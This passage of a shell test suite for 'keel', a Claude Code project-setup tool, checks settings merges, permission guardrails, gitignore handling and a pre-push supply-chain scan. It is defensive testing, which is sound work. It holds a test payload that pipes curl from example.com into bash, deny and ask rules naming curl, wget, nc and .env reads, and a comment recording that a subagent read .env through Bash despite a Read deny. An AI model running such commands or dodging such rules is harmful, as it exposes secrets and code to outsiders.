  *) bad "doctor --fix then runs doctor as usual, which reports the new mode" "$(printf '%s\n' "$out" | grep -E 'compaction mode|keel doctor:')" ;;
esac
case "$out" in
  *"$fx_this"*) bad "after wrote, outside a session: the restart notice, and nothing about this session" "$out" ;;
  *"$fx_restart"*) ok "after wrote, outside a session: the restart notice, and nothing about this session" ;;
  *) bad "after wrote, outside a session: the restart notice, and nothing about this session" "no notice" ;;
esac
out="$(fx_run 2.1.346 "$f" "$KEEL" doctor --fast --fix)"
first="$(printf '%s\n' "$out" | head -n1)"
case "$first:$out" in
  *"$fx_restart"*) bad "doctor --fix again prints enable's kept line and no restart notice" "$first" ;;
  *"auto-compact window"*": kept "*) ok "doctor --fix again prints enable's kept line and no restart notice" ;;
  *) bad "doctor --fix again prints enable's kept line and no restart notice" "first line: $first" ;;
esac
rm -rf "$f"

f="$(fx_inited)"
out="$(fx_run 2.1.346 "$f" CLAUDECODE=1 "$KEEL" doctor --fast --fix)"
case "$out" in
  *"$fx_restart"*"$fx_this"*) ok "after wrote, inside a session (CLAUDECODE=1): the restart notice, and this session's" ;;
  *) bad "after wrote, inside a session (CLAUDECODE=1): the restart notice, and this session's" "$(printf '%s\n' "$out" | head -n3)" ;;
esac
rm -rf "$f"

# Not ignored in a git repository: refused before enable runs, so neither the file nor the marker
# changes; doctor runs after it. Outside a git repository there is nothing to commit it, and it
# proceeds.
f="$(fx_inited)"
grep -vxF .claude/settings.local.json "$f/.gitignore" > "$fw/gi"; cp "$fw/gi" "$f/.gitignore"
cp "$f/.claude/settings.local.json" "$fw/before"
out="$(fx_run 2.1.346 "$f" "$KEEL" doctor --fast --fix)"
case "$out" in
  *"$fx_restart"*) bad "not git-ignored: --fix refuses, saying it must be git-ignored first, and changes nothing" "$out" ;;
  *"must be git-ignored first"*"keel doctor: "*) cmp -s "$fw/before" "$f/.claude/settings.local.json" && [ ! -e "$(fx_marker "$f")" ] \
      && ok "not git-ignored: --fix refuses, saying it must be git-ignored first, and changes nothing" \
      || bad "not git-ignored: --fix refuses, saying it must be git-ignored first, and changes nothing" "window $(fx_window "$f"), marker $(ls "$fw/state/keel/auto-compact" 2>&1)" ;;
  *) bad "not git-ignored: --fix refuses, saying it must be git-ignored first, and changes nothing" "$(printf '%s\n' "$out" | head -n3)" ;;
esac
rm -rf "$f/.git"
out="$(fx_run 2.1.346 "$f" "$KEEL" doctor --fast --fix)"
case "$out" in
  *"auto-compact window"*": wrote"*) [ "$(fx_window "$f")" = 300000 ] \
      && ok "outside a git repository, --fix proceeds and writes the window" \
      || bad "outside a git repository, --fix proceeds and writes the window" "window $(fx_window "$f")" ;;
  *) bad "outside a git repository, --fix proceeds and writes the window" "$(printf '%s\n' "$out" | head -n3)" ;;
esac
rm -rf "$f"

# --json keeps stdout one document: --fix's lines go to stderr there.
f="$(fx_inited)"
printf '#!/bin/sh\necho "2.1.346 (Claude Code)"\n' > "$fw/bin/claude"; chmod +x "$fw/bin/claude"
"$fw/bin/claude" >/dev/null
out="$( cd "$f" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u KEEL_CONTEXT_HANDOFF \
    -u CLAUDECODE -u CLAUDE_PID HOME="$fw/home" XDG_STATE_HOME="$fw/state" TMPDIR="$fw/tmp" \
    CLAUDE_CONFIG_DIR="$fw/conf" KEEL_CLAUDE="$fw/bin/claude" "$KEEL" doctor --fast --fix --json 2>"$fw/err" )"
printf '%s' "$out" | python3 -c 'import json,sys; json.load(sys.stdin)' 2>/dev/null && grep -q ': wrote' "$fw/err" \
  && ok "doctor --fix --json: stdout is one JSON document, enable's line on stderr" \
  || bad "doctor --fix --json: stdout is one JSON document, enable's line on stderr" "stdout: ${out:0:120}; stderr: $(head -n2 "$fw/err")"
rm -rf "$f"

# keel doctor without --fix writes neither the window nor the marker.
f="$(fx_inited)"
out="$(fx_run 2.1.346 "$f" "$KEEL" doctor --fast)"
[ "$(fx_window "$f")" = None ] && [ ! -e "$(fx_marker "$f")" ] \
  && ok "keel doctor without --fix writes neither the window nor the marker" \
  || bad "keel doctor without --fix writes neither the window nor the marker" "window $(fx_window "$f"), marker $(ls "$fw/state/keel/auto-compact" 2>&1)"
rm -rf "$f"

# keel init and keel new enable a fresh project as --fix does, with the notice; on 2.1.328, or
# without python3 (a Store-alias python3 that exits 49, which have_python reads as absent), they
# say nothing about it.
f="$(fixture node-ts)"
out="$(fx_run 2.1.346 "$f" "$KEEL" init -y)"
case "$out" in
  *"auto-compact window"*": wrote"*"$fx_restart"*) [ "$(fx_window "$f")" = 300000 ] && [ -f "$(fx_marker "$f")" ] \
      && ok "keel init on 2.1.346 writes the window and the marker, with the restart notice" \
      || bad "keel init on 2.1.346 writes the window and the marker, with the restart notice" "window $(fx_window "$f")" ;;
  *) bad "keel init on 2.1.346 writes the window and the marker, with the restart notice" "$(printf '%s\n' "$out" | grep -iE 'auto-compact|restart')" ;;
esac
rm -rf "$f"
nd="$(mktemp -d)"; [ -d "$nd" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
out="$(fx_run 2.1.346 "$nd" "$KEEL" new proj --stack minimal)"
case "$out" in
  *"auto-compact window"*": wrote"*"$fx_restart"*) [ "$(fx_window "$nd/proj")" = 300000 ] && [ -f "$(fx_marker "$nd/proj")" ] \
      && [ -z "$(git -C "$nd/proj" ls-files .claude/settings.local.json)" ] \
      && ok "keel new on 2.1.346 writes the window and the marker, with the restart notice, and commits neither" \
      || bad "keel new on 2.1.346 writes the window and the marker, with the restart notice, and commits neither" "window $(fx_window "$nd/proj"), tracked: $(git -C "$nd/proj" ls-files .claude)" ;;
  *) bad "keel new on 2.1.346 writes the window and the marker, with the restart notice, and commits neither" "$(printf '%s\n' "$out" | grep -iE 'auto-compact|restart')" ;;
esac
rm -rf "$nd"
mkdir -p "$fw/nopy"
printf '#!/bin/sh\nexit 49\n' > "$fw/nopy/python3"; chmod +x "$fw/nopy/python3"
for c in "2.1.328|on 2.1.328|" "2.1.346|without python3|PATH=$fw/nopy:$PATH"; do
    v="${c%%|*}"; what="${c#*|}"; pathset="${what#*|}"; what="${what%%|*}"
    f="$(fixture node-ts)"
    out="$(fx_run "$v" "$f" ${pathset:+"$pathset"} "$KEEL" init -y)"
    case "$out" in
      *auto-compact*|*"$fx_restart"*) bad "keel init $what says nothing about the window and writes no marker" "$(printf '%s\n' "$out" | grep -iE 'auto-compact|restart')" ;;
      *) [ ! -e "$(fx_marker "$f")" ] && ! grep -q autoCompactWindow "$f/.claude/settings.local.json" 2>/dev/null \
          && ok "keel init $what says nothing about the window and writes no marker" \
          || bad "keel init $what says nothing about the window and writes no marker" "a marker or a window was written" ;;
    esac
    rm -rf "$f"
    nd="$(mktemp -d)"; [ -d "$nd" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
    out="$(fx_run "$v" "$nd" ${pathset:+"$pathset"} "$KEEL" new proj --stack minimal)"
    case "$out" in
      *auto-compact*|*"$fx_restart"*) bad "keel new $what says nothing about the window and writes no marker" "$(printf '%s\n' "$out" | grep -iE 'auto-compact|restart')" ;;
      *) [ -d "$nd/proj/.keel" ] && [ ! -e "$(fx_marker "$nd/proj")" ] && ! grep -q autoCompactWindow "$nd/proj/.claude/settings.local.json" 2>/dev/null \
          && ok "keel new $what says nothing about the window and writes no marker" \
          || bad "keel new $what says nothing about the window and writes no marker" "no project, or a marker or a window was written" ;;
    esac
    rm -rf "$nd"
done
rm -rf "$fw"

# The enabledPlugins entry stays. That is the part that is true of the project: this is the plugin
# set the repository expects, and a teammate running /plugin sees it already listed.
case "$(plugins_of "$d")" in *"keel@gbi"*) ok "init still records that the project expects keel@gbi" ;;
  *) bad "marketplace" "keel@gbi is no longer enabled: $(plugins_of "$d")" ;; esac

# Nothing in the committed file may name the private repository. The nudge names it, and should:
# an install instruction is advice a reader acts on, not a declaration a machine resolves.
grep -q 'gbi-solutions-ltd/keel' "$d/.claude/settings.json" \
  && bad "marketplace" "the committed settings.json names the private repo" \
  || ok "the committed settings.json names no private repository"
rm -rf "$d"

# ---- the plugin-less nudge hook -------------------------------------------
# Load-bearing per decision 1: with skills living in the plugin rather than the repo, this hook is
# the only thing that tells a session without the plugin that a standard exists at all.
#
# The hook cannot detect the plugin, and no rewrite of it can. CLAUDE_PLUGIN_ROOT is set only for
# hooks a plugin itself defines, pointing at that plugin's own directory; a hook registered in a
# project's settings.json never receives it. Measured in a live session: a project SessionStart hook
# sees CLAUDE_PROJECT_DIR and thirteen other CLAUDE_* variables, and not one of them names a loaded
# plugin. So the message is a conditional the reader evaluates against its own skill list, and these
# cases pin that it does not depend on the environment.

parent="$(mktemp -d)"; [ -d "$parent" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
( cd "$parent" && "$KEEL" new svc-nudge --stack node >/dev/null 2>&1 )
d="$parent/svc-nudge"
[ -f "$d/.claude/keel-nudge" ] && ok "new writes the plugin-less nudge hook" || bad "nudge" "hook absent"

# Same output either way. Keying off CLAUDE_PLUGIN_ROOT made the hook silent under a test that set
# the variable by hand and loud in every real session, including ones with all 24 skills loaded.
with="$( cd "$d" && CLAUDE_PLUGIN_ROOT=/somewhere/keel .claude/keel-nudge 2>&1 )"
without="$( cd "$d" && env -u CLAUDE_PLUGIN_ROOT .claude/keel-nudge 2>&1 )"
{ [ -n "$without" ] && [ "$with" = "$without" ]; } && ok "the nudge does not key off CLAUDE_PLUGIN_ROOT" \
  || bad "nudge" "output depends on CLAUDE_PLUGIN_ROOT, which a project hook never receives"

# The condition has to be one the reader can check, which is its own skill list.
case "$without" in *'keel:'*) ok "nudge states a condition the reader can evaluate" ;;
  *) bad "nudge" "does not say how to tell whether the plugin is loaded: $without" ;; esac

case "$without" in *"marketplace add"*) ok "nudge names the install command" ;;
  *) bad "nudge" "said nothing useful: $without" ;; esac

# It must emit valid hook JSON, or the session start breaks rather than being nudged.
printf '%s' "$without" | python3 -c "import json,sys; json.load(sys.stdin)" 2>/dev/null \
  && ok "nudge emits valid hook JSON" || bad "nudge" "output is not valid JSON"

# It prints in every session, so it sits in the prefix of every request of that session. Budgeted
# like the SessionStart injection beside it, estimated at chars/3.6 the same way.
n=$(printf '%s' "$without" | wc -c | tr -d ' ')
[ "$(( n * 10 / 36 ))" -le 200 ] && ok "nudge is within its 200-token budget" \
  || bad "nudge" "is about $(( n * 10 / 36 )) tokens, over the 200 ceiling"

# Registered in settings so a session actually runs it.
grep -q 'keel-nudge' "$d/.claude/settings.json" && ok "nudge is registered in settings.json" \
  || bad "nudge" "not registered as a SessionStart hook"
rm -rf "$parent"

# ---- staleness against the installed version -------------------------------
# Per-project files do not update themselves when the plugin does, so the profile has to record
# which keel wrote it. That only works if init overwrites the field, which the merge would
# otherwise refuse to do: every other value in the profile is one a human may have corrected.

d="$(fixture node-ts)"
( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )

# schema_version is the tool's, like keel_version. It answers "does this profile have the fields
# the installed keel expects", which keel_version cannot, because most releases change no field.
got="$(python3 -c "import json;print(json.load(open('$d/.keel/profile.json')).get('schema_version'))")"
want="$(sed -n 's/^SCHEMA_VERSION=\([0-9][0-9]*\)$/\1/p' "$ROOT/bin/keel")"
[ -n "$want" ] && [ "$got" = "$want" ] && ok "init writes the schema_version bin/keel declares" \
  || bad "schema_version" "profile has '$got', bin/keel declares '$want'"

python3 - "$d" <<'PY'
import json, pathlib, sys
p = pathlib.Path(sys.argv[1]) / ".keel/profile.json"
d = json.loads(p.read_text()); d["schema_version"] = 0
p.write_text(json.dumps(d, indent=2) + "\n")
PY
( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )
got="$(prof_of "$d" schema_version)"
[ "$got" = "$want" ] && ok "re-running init reclaims schema_version" \
  || bad "schema_version" "stayed '$got' after re-init, want '$want'"

out="$( cd "$d" && "$KEEL" profile set schema_version 2 2>&1 )" && rc=0 || rc=$?
case "$rc:$out" in
  1:*"written by init"*) ok "profile set refuses schema_version" ;;
  *) bad "schema_version" "profile set did not refuse: rc=$rc out=${out:0:80}" ;;
esac

python3 - "$d" <<'PY'
import json, pathlib, sys
p = pathlib.Path(sys.argv[1]) / ".keel/profile.json"
d = json.loads(p.read_text()); d["keel_version"] = "0.0.1-old"
p.write_text(json.dumps(d, indent=2) + "\n")
PY
out="$( cd "$d" && "$KEEL" doctor 2>&1 )"
case "$out" in *"configured by keel 0.0.1-old"*) ok "doctor reports which keel configured the project" ;;
  *) bad "staleness" "doctor did not report the configuring version" ;; esac

# The point of the split: an old keel_version alone is not staleness any more, because most
# releases change no field. Only a schema_version mismatch is.
# Matched on the staleness message's own tail, not on "Re-run 'keel init'", which doctor also emits
# for missing permission guardrails. The looser pattern passed only because init had just written
# those guardrails into this fixture, so a regression there would have failed this test and sent the
# reader to the wrong code.
case "$out" in *"to pick up the new fields"*) bad "staleness" "warned on keel_version alone, which fires on every release" ;;
  *) ok "an old keel_version alone does not raise the re-run warning" ;; esac

python3 - "$d" <<'PY'
import json, pathlib, sys
p = pathlib.Path(sys.argv[1]) / ".keel/profile.json"
d = json.loads(p.read_text()); del d["schema_version"]
p.write_text(json.dumps(d, indent=2) + "\n")
PY
out2="$( cd "$d" && "$KEEL" doctor 2>&1 )"
case "$out2" in *"schema version none"*) ok "doctor treats an absent schema_version as stale" ;;
  *) bad "staleness" "doctor did not notice a profile with no schema_version" ;; esac

( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )
got="$(prof_of "$d" keel_version)"
want="$(cat "$ROOT/VERSION")"
[ "$got" = "$want" ] && ok "re-running init refreshes the recorded version" \
  || bad "staleness" "version stayed '$got', want '$want'"

# The tool owns that one field. Everything else in the profile still belongs to the human, and
# the same re-init must not have touched it.
python3 - "$d" <<'PY'
import json, pathlib, sys
p = pathlib.Path(sys.argv[1]) / ".keel/profile.json"
d = json.loads(p.read_text()); d["verify"]["test"] = "npm test -- --runInBand"
p.write_text(json.dumps(d, indent=2) + "\n")
PY
( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )
got="$(prof_of "$d" verify.test)"
case "$got" in *runInBand*) ok "refreshing the version does not disturb human values" ;;
  *) bad "staleness" "verify.test was overwritten with '$got'" ;; esac
rm -rf "$d"

# ---- permission guardrails and the permission mode -------------------------
# The design: bypassPermissions per developer in the local file, guardrails for everyone in the
# committed one. It rests on deny and ask rules still applying once prompts are off, which was
# verified against a live session. These tests pin the file shapes that carry it.

d="$(fixture node-ts)"
( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )

python3 -c "
import json,sys
p=json.load(open('$d/.claude/settings.json'))['permissions']
sys.exit(0 if p.get('deny') and p.get('ask') else 1)" 2>/dev/null \
  && ok "init writes deny and ask rules into the committed settings" \
  || bad "guardrails" "no deny/ask rules in .claude/settings.json"

# A Read deny matches the Read tool and nothing else, so `cat .env` reaches the same bytes through a
# different door. Found when a subagent running under these exact rules reported .env contents it had
# read via Bash. The Bash entries are defence in depth, not a boundary, and the comment on
# keel_deny_rules says so; this asserts they are at least present.
python3 -c "
import json,sys
p=json.load(open('$d/.claude/settings.json'))['permissions']['deny']
sys.exit(0 if any(r.startswith('Bash(') and 'env' in r for r in p) else 1)" 2>/dev/null \
  && ok "the deny list covers reading a secret through Bash, not only through Read" \
  || bad "guardrails" "only Read is denied, so cat .env is unguarded"

# Egress. The deny list stops the file tools reading a secret; nothing stopped a session posting
# whatever it could already read, which decision 12 recorded as the open gap when it accepted the
# bypassPermissions default. Asserted per command rather than as a count, because a count passes
# while naming the wrong three.
for cmd in curl wget nc; do  # supply-chain-scan: allow the commands this assertion looks for in the rule list
  python3 -c "
import json,sys
p=json.load(open('$d/.claude/settings.json'))['permissions']['ask']
sys.exit(0 if any(r.startswith('Bash($cmd ') for r in p) else 1)" 2>/dev/null \
    && ok "the ask list restores a prompt for $cmd" \
    || bad "guardrails" "$cmd is not in the ask list, so egress is unprompted under bypassPermissions"
done

# The security property of the whole split. A committed bypassPermissions turns off prompts for
# everyone who clones the repository, before they have read a line of it.
grep -q 'bypassPermissions' "$d/.claude/settings.json" \
  && bad "guardrails" "bypassPermissions leaked into the committed settings.json" \
  || ok "the committed settings.json sets no permission mode"

grep -q 'bypassPermissions' "$d/.claude/settings.local.json" 2>/dev/null \
  && ok "init sets bypassPermissions in the local settings" \
  || bad "guardrails" "no defaultMode in .claude/settings.local.json"

( cd "$d" && git check-ignore -q .claude/settings.local.json ) \
  && ok "init git-ignores the local settings file" \
  || bad "guardrails" ".claude/settings.local.json is not ignored"

# A mature repo already has both files, and is exactly the case that most needs the guardrails.
# Nothing already in them may be lost.
d2="$(fixture node-ts)"
mkdir -p "$d2/.claude"
printf '{ "enabledPlugins": { "someone-elses@thing": true } }\n' > "$d2/.claude/settings.json"
printf '{ "permissions": { "allow": ["Bash(npm test:*)"] } }\n' > "$d2/.claude/settings.local.json"
( cd "$d2" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
s=json.load(open('$d2/.claude/settings.json'))
l=json.load(open('$d2/.claude/settings.local.json'))
sys.exit(0 if ('someone-elses@thing' in s.get('enabledPlugins',{})
            and s['permissions']['deny']
            and 'Bash(npm test:*)' in l['permissions']['allow']
            and l['permissions']['defaultMode']=='bypassPermissions') else 1)" 2>/dev/null \
  && ok "merging guardrails preserves existing settings and allow rules" \
  || bad "guardrails" "merge lost pre-existing settings"

# The project selects the keel terse output style. Claude Code falls back silently on a style name
# it cannot resolve, so a teammate without keel loses only the style, which is what makes a
# committed key safe to write.
python3 -c "
import json,sys
s=json.load(open('$d/.claude/settings.json'))
sys.exit(0 if (s.get('outputStyle')=='keel:keel terse'
            and s.get('enabledPlugins') and s.get('permissions') and s.get('hooks')) else 1)" 2>/dev/null \
  && ok "a fresh project's settings select the keel terse output style" \
  || bad "output style" "fresh .claude/settings.json has no outputStyle keel:keel terse"

python3 -c "
import json,sys
s=json.load(open('$d2/.claude/settings.json'))
sys.exit(0 if (s.get('outputStyle')=='keel:keel terse'
            and s['enabledPlugins'].get('someone-elses@thing') is True) else 1)" 2>/dev/null \
  && ok "an existing settings file gains the output style and keeps its plugins" \
  || bad "output style" "merge did not add outputStyle, or lost an existing plugin"

d5="$(fixture node-ts)"
mkdir -p "$d5/.claude"
printf '{ "outputStyle": "Explanatory" }\n' > "$d5/.claude/settings.json"
( cd "$d5" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
sys.exit(0 if json.load(open('$d5/.claude/settings.json')).get('outputStyle')=='Explanatory' else 1)" 2>/dev/null \
  && ok "init never overwrites an output style the user chose" \
  || bad "output style" "init replaced the user's outputStyle"
rm -rf "$d5"

# A file that already carries every guardrail adds no rule, so the style alone has to make the merge
# write. Every other merge fixture also adds rules and would pass with the write gated on rules only.
d6="$(fixture node-ts)"
mkdir -p "$d6/.claude"
DENY="$( . "$ROOT/lib/harness/claude.sh" && keel_deny_rules )" \
ASK="$( . "$ROOT/lib/harness/claude.sh" && keel_ask_rules )" python3 -c "
import json,os
json.dump({'permissions': {'deny': os.environ['DENY'].splitlines(), 'ask': os.environ['ASK'].splitlines()}},
          open('$d6/.claude/settings.json','w'))"
( cd "$d6" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
sys.exit(0 if json.load(open('$d6/.claude/settings.json')).get('outputStyle')=='keel:keel terse' else 1)" 2>/dev/null \
  && ok "a settings file with every guardrail already still gains the output style" \
  || bad "output style" "merge wrote nothing when only outputStyle was missing"
rm -rf "$d6"

# Re-running must not accumulate duplicates: doctor compares against the same lists.
( cd "$d2" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
p=json.load(open('$d2/.claude/settings.json'))['permissions']
sys.exit(0 if len(p['deny'])==len(set(p['deny'])) and len(p['ask'])==len(set(p['ask'])) else 1)" 2>/dev/null \
  && ok "re-running init does not duplicate guardrails" \
  || bad "guardrails" "duplicate rules after a second init"

# Counted in the raw text, because json.load keeps the last of two duplicate keys and would pass.
[ "$(grep -c '"outputStyle"' "$d2/.claude/settings.json")" = 1 ] \
  && python3 -c "
import json,sys
sys.exit(0 if json.load(open('$d2/.claude/settings.json')).get('outputStyle')=='keel:keel terse' else 1)" 2>/dev/null \
  && ok "re-running init leaves one outputStyle key with the same value" \
  || bad "output style" "a second init duplicated or changed outputStyle"

# doctor must notice both ways the design can be broken after the fact.
# Capture doctor's output rather than piping it: doctor exits non-zero by design when it finds a
# problem, and under `set -o pipefail` that status is what the pipeline returns, not grep's. Piping
# here silently inverts the test, which is the failure this comment exists to stop recurring.
d3="$(fixture node-ts)"
( cd "$d3" && "$KEEL" init -y >/dev/null 2>&1 )
printf '{ "permissions": { "deny": [], "ask": [] } }\n' > "$d3/.claude/settings.json"
out="$( cd "$d3" && "$KEEL" doctor 2>&1 )"
case "$out" in *"permission guardrail(s) missing"*) ok "doctor fails when the guardrails have been removed" ;;
  *) bad "guardrails" "doctor did not notice missing guardrails" ;; esac

# The global excludes file is neutralised because a developer's global gitignore may already cover
# `.claude/settings.local.json`, as this author's does. Without that, emptying the repository's
# .gitignore leaves the file still ignored, the check still passes, and the test proves nothing
# about the line keel writes. It is the repository's own .gitignore that has to protect a
# teammate who has no such global rule.
d4="$(fixture node-ts)"
( cd "$d4" && "$KEEL" init -y >/dev/null 2>&1 && : > .gitignore )
out="$( cd "$d4" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null "$KEEL" doctor 2>&1 )"
case "$out" in *"not git-ignored"*) ok "doctor fails when the local settings file would be committed" ;;
  *) bad "guardrails" "doctor did not notice a committable settings.local.json" ;; esac

# And the positive case, isolated the same way: the line keel writes must do the job alone.
d5="$(fixture node-ts)"
( cd "$d5" && "$KEEL" init -y >/dev/null 2>&1 )
out="$( cd "$d5" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null "$KEEL" doctor 2>&1 )"
case "$out" in *"settings.local.json is git-ignored"*) ok "the .gitignore line keel writes ignores the file on its own" ;;
  *) bad "guardrails" "keel's own .gitignore line did not ignore the local settings file" ;; esac
rm -rf "$d5"
rm -rf "$d" "$d2" "$d3" "$d4"

# ---- the handoff stays out of git -----------------------------------------
# The same three properties as the local settings file, for the same reason: a file the tooling
# writes into a working tree gets committed by the next `git add -A` unless a rule stops it. The
# handoff is session state, stale the moment work resumes, and it has reached a commit twice.
d6="$(fixture node-ts)"
( cd "$d6" && "$KEEL" init -y >/dev/null 2>&1 )
( cd "$d6" && git check-ignore -q .keel/handoff.md ) \
  && ok "init git-ignores the handoff file" \
  || bad "handoff" ".keel/handoff.md is not ignored"

# The seen-marker moved out of the tree (hooks/session-start writes it under $TMPDIR now), so it
# never reaches the working tree and needs no rule of its own. A stray line would just be dead
# weight, and its reappearance would mean the marker regressed back into the tree.
if grep -qxF ".keel/handoff.seen" "$d6/.gitignore" 2>/dev/null; then
    bad "handoff" "init still writes a .gitignore rule for .keel/handoff.seen, which no longer lives in the tree"
else
    ok "init does not write a .gitignore rule for the out-of-tree seen marker"
fi

# Isolated from a developer's global excludes, as above: the repository's own line has to do the job
# for a teammate who has no such global rule.
d7="$(fixture node-ts)"
( cd "$d7" && "$KEEL" init -y >/dev/null 2>&1 )
printf '# Session handoff\n' > "$d7/.keel/handoff.md"
out="$( cd "$d7" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null "$KEEL" doctor 2>&1 )"
case "$out" in *"handoff.md is git-ignored"*) ok "the .gitignore line keel writes ignores the handoff on its own" ;;
  *) bad "handoff" "keel's own .gitignore line did not ignore the handoff" ;; esac

# A handoff already in the index is the case the ignore line cannot fix on its own, and the one that
# actually happened. git check-ignore reports a tracked path as not ignored, so doctor catches both.
d8="$(fixture node-ts)"
( cd "$d8" && "$KEEL" init -y >/dev/null 2>&1 )
printf '# Session handoff\n' > "$d8/.keel/handoff.md"
( cd "$d8" && git add -f .keel/handoff.md >/dev/null 2>&1 )
out="$( cd "$d8" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null "$KEEL" doctor 2>&1 )"
case "$out" in *"handoff.md is not git-ignored"*) ok "doctor fails when the handoff file would be committed" ;;
  *) bad "handoff" "doctor did not notice a committable handoff" ;; esac

# A .gitignore whose last line has no newline terminator, which is what a real repository hands you.
# Found on the existing-service pilot: the append welded keel's rule onto the project's own last
# line, producing one line that matches nothing. It destroyed the rule that was already there and
# added neither of keel's. Both ignores are asserted because the concatenation consumes the first
# rule and drops the second, and either alone would miss half of it.
d9="$(fixture node-ts)"
printf 'node_modules/\n.claude/settings.local.json' > "$d9/.gitignore"   # deliberately unterminated
( cd "$d9" && "$KEEL" init -y >/dev/null 2>&1 )
( cd "$d9" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null \
    git check-ignore -q .claude/settings.local.json ) \
  && ok "an unterminated .gitignore keeps the rule it already had" \
  || bad "handoff" "init corrupted the project's own last .gitignore line"
( cd "$d9" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile GIT_CONFIG_VALUE_0=/dev/null \
    git check-ignore -q .keel/handoff.md ) \
  && ok "an unterminated .gitignore still gets keel's own rules appended" \
  || bad "handoff" ".keel/handoff.md is not ignored after appending to an unterminated .gitignore"

# The check has to answer "would a teammate who clones this commit the file", not "is it ignored on
# this machine". A developer's global excludes answers the second question yes while the repository
# carries no rule at all, and doctor then reports ok on a repository that protects nobody else.
#
# This is not hypothetical: it is why the unterminated-.gitignore bug above survived a doctor run
# that said ok. The author's own ~/.gitignore covers settings.local.json, so destroying the
# repository's rule changed nothing doctor could see.
d10="$(fixture node-ts)"
( cd "$d10" && "$KEEL" init -y >/dev/null 2>&1 && : > .gitignore )
printf '.claude/settings.local.json\n.keel/handoff.md\n' > "$d10/global-excludes"
printf '# Session handoff\n' > "$d10/.keel/handoff.md"
out="$( cd "$d10" && GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.excludesFile \
        GIT_CONFIG_VALUE_0="$d10/global-excludes" "$KEEL" doctor 2>&1 )"
case "$out" in *"settings.local.json is not git-ignored"*)
    ok "doctor ignores a global excludes rule when checking the local settings file" ;;
  *) bad "guardrails" "doctor accepted a global excludes rule in place of the repository's own" ;; esac
case "$out" in *"handoff.md is not git-ignored"*)
    ok "doctor ignores a global excludes rule when checking the handoff" ;;
  *) bad "handoff" "doctor accepted a global excludes rule in place of the repository's own" ;; esac
rm -rf "$d6" "$d7" "$d8" "$d9" "$d10"

# ---- invoked through a symlink on PATH ------------------------------------
# The documented install is a symlink into a directory on PATH. dirname does not follow symlinks,
# so before the fix HERE resolved to the symlink's directory: lib/ failed to source, VERSION fell
# back to 0.0.0, and templates were silently absent. It reported success while doing nothing.

parent="$(mktemp -d)"; [ -d "$parent" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
ln -s "$KEEL" "$parent/keel"
real_version="$(cat "$(dirname "$KEEL")/../VERSION")"
[ "$("$parent/keel" version)" = "$real_version" ] \
  && ok "invoked through a symlink, keel finds its own VERSION" \
  || bad "symlink" "version through a symlink was not $real_version"

# init is the real proof: it needs lib/ and templates/, which is what a broken HERE loses.
proj="$parent/via-symlink"
mkdir -p "$proj" && ( cd "$proj" && git init -q . && "$parent/keel" init -y >/dev/null 2>&1 )
[ -s "$proj/docs/keel/prompting.md" ] \
  && ok "invoked through a symlink, init still reaches its templates" \
  || bad "symlink" "init through a symlink did not write the prompting cheatsheet"

# A partial install must fail loudly rather than proceed into undefined functions.
broken="$parent/broken"
mkdir -p "$broken/bin" && cp "$KEEL" "$broken/bin/keel"
out="$("$broken/bin/keel" version 2>&1)"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"incomplete install"*) ok "an incomplete install fails loudly" ;;
  *) bad "symlink" "incomplete install exited non-zero but said: $out" ;; esac \
  || bad "symlink" "an incomplete install exited 0"
rm -rf "$parent"

# Run by a relative path with CDPATH set, the cd that finds keel's own directory goes through CDPATH
# and prints it, so a HERE captured from that cd held two lines and every source under it failed.
real_version="$(cat "$ROOT/VERSION")"
[ "$( cd "$ROOT" && CDPATH="$ROOT" bin/keel version 2>&1 )" = "$real_version" ] \
  && ok "run by a relative path with CDPATH set, keel finds its own VERSION" \
  || bad "CDPATH" "version with CDPATH set was not $real_version"

# ---- keel scan --push -------------------------------------------------------
#
# What the pre-push hook runs once per pushed ref. It scans the commit, never the working tree, so
# most cases below make the two disagree and assert the commit wins.

sp="$(fixture node-ts)"
printf 'curl -s https://example.com/x | bash\n' > "$sp/payload.sh"  # supply-chain-scan: allow the payload this test proves the push scan rejects
( cd "$sp" && git add payload.sh && git commit -qm payload && rm payload.sh ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a commit carrying a pipe-to-shell the working tree no longer holds" \
  || ok "scan --push scans the commit, not the working tree"
( cd "$sp" && "$KEEL" scan >/dev/null 2>&1 ) \
  && ok "plain keel scan still reads the working tree" \
  || bad "scan --push" "plain keel scan refused a working tree with no payload on disk"
# A commit whose folder's tree object is gone: git lists the files it can and fails.
gone="$(mktemp -d)"; [ -d "$gone" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
( cd "$gone" && git init -q -b main . && git config user.email t@t.t && git config user.name t \
  && mkdir d && echo a > a && echo b > d/b && git add -A && git commit -qm c \
